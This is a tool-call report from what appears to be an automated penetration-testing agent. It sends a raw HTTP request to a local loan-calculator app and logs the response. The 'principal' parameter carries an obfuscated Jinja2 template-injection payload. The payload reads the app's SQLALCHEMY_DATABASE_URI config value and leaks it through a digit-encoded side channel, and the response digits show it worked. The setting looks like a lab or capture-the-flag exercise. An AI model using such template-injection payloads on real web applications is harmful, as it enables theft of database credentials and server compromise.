# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-23
- **Identifier**: packet_mode_lowercase_unknown_
- **Call ID**: 3JDcWYgxjLguovySDoo6DYgGsHM

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: "no"
keyword: loan_principal
method: GET
packet: |
    GET /total_loan_payments?principal=%7B%25set+u%3D%27%25c%27%2595%25%7D%7B%25set+val%3D%27%25%28%27+~+%27SQLALCHEMY%27+~+u+~+%27DATABASE%27+~+u+~+%27URI%29s%27+%25+config%25%7D%7B%25for+c+in+val%25%7D%7B%25if+c+in+%27sABCDEHILMQRSTUY%25%27%25%7D%7B%25else%25%7D%7B%25if+c+in+%27abcdefghi%27%25%7D%7B%25print%281%29%25%7D%7B%25elif+c+in+%27jklmnop%27%25%7D%7B%25print%282%29%25%7D%7B%25elif+c+in+%27qrstuvw%27%25%7D%7B%25print%283%29%25%7D%7B%25elif+c+in+%27xyz%27%25%7D%7B%25print%284%29%25%7D%7B%25else%25%7D%7B%25print%289%29%25%7D%7B%25endif%25%7D%7B%25endif%25%7D%7B%25endfor%25%7D%7B%25print%287%2A7%29%25%7D&payment=212.47&term=60 HTTP/1.1
    Host: 127.0.0.1:32848
    User-Agent: Mozilla/5.0
    Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI
redirect-times: 3
show-request: "no"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [GET] http://127.0.0.1:32848/total_loan_payments?principal=%7B%25set+u%3D%27%25c%27%2595%25%7D%7B%25set+val%3D%27%25%28%27+~+%27SQLALCHEMY%27+~+u+~+%27DATABASE%27+~+u+~+%27URI%29s%27+%25+config%25%7D%7B%25for+c+in+val%25%7D%7B%25if+c+in+%27sABCDEHILMQRSTUY%25%27%25%7D%7B%25else%25%7D%7B%25if+c+in+%27abcdefghi%27%25%7D%7B%25print%281%29%25%7D%7B%25elif+c+in+%27jklmnop%27%25%7D%7B%25print%282%29%25%7D%7B%25elif+c+in+%27qrstuvw%27%25%7D%7B%25print%283%29%25%7D%7B%25elif+c+in+%27xyz%27%25%7D%7B%25print%284%29%25%7D%7B%25else%25%7D%7B%25print%289%29%25%7D%7B%25endif%25%7D%7B%25endif%25%7D%7B%25endfor%25%7D%7B%25print%287%2A7%29%25%7D&payment=212.47&term=60 (https=false)
[info] request packet (767 bytes):
GET /total_loan_payments?principal=%7B%25set+u%3D%27%25c%27%2595%25%7D%7B%25set+val%3D%27%25%28%27+~+%27SQLALCHEMY%27+~+u+~+%27DATABASE%27+~+u+~+%27URI%29s%27+%25+config%25%7D%7B%25for+c+in+val%25%7D%7B%25if+c+in+%27sABCDEHILMQRSTUY%25%27%25%7D%7B%25else%25%7D%7B%25if+c+in+%27abcdefghi%27%25%7D%7B%25print%281%29%25%7D%7B%25elif+c+in+%27jklmnop%27%25%7D%7B%25print%282%29%25%7D%7B%25elif+c+in+%27qrstuvw%27%25%7D%7B%25print%283%29%25%7D%7B%25elif+c+in+%27xyz%27%25%7D%7B%25print%284%29%25%7D%7B%25else%25%7D%7B%25print%289%29%25%7D%7B%25endif%25%7D%7B%25endif%25%7D%7B%25endfor%25%7D%7B%25print%287%2A7%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 227ns, connect: 325.425µs, server: 14.93393ms, total: 16.114319ms
[info] response: HTTP/1.1 200 OK (body size: 137)
[info] response packet [size:380] saved to /home/djx/yakit-projects/temp/http-response-2382267611.txt
[info] response packet (380 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 07:45:11 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 137


        { "loan_principal": "999949" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
        
[info] searching keyword pattern: loan_principal
[info] keyword match:
   9 | Content-Length: 137
  10 | 
  11 | 
  12 >         { "loan_principal": "999949" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
                   ^~~~~~~~~~~~~~~                                                                                                    
  13 |         

``````````

## STDERR

(empty)
